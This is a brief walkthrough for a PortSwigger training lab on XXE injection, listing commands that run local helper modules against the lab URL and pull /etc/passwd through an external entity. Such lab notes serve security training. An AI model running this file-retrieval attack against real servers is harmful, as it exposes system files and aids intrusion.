# Exploiting XXE using external entities to retrieve files

https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-retrieve-files

## Exploit

1. `python -m lib.xxe.probe <lab-url>` — the response echoes the file, so this is non-blind.
2. `python -m lib.xxe.retrieve <lab-url> --file file:///etc/passwd`
3. Submit the `/etc/passwd` contents shown in the response.
